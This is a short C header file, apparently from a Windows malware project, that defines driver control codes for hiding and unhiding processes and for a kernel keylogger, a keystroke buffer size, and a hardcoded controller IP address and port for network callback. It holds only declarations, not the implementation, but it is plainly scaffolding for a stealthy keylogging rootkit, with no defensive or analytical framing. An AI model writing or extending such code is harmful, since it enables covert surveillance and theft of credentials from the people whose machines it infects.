#ifndef MAIN_H
#define MAIN_H

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winioctl.h> 
#include <winsock2.h>
#include <ws2tcpip.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#pragma comment(lib, "ws2_32.lib")

#define MAX_KEYLOGGING_KEYS 2048

#define IOCTL_HIDE_PROCESS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_TEST         CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNHIDE_PROCESS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOGGER    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define HOST_IP "192.168.1.25"  

#define HOST_PORT 9001

#endif // MAIN_H
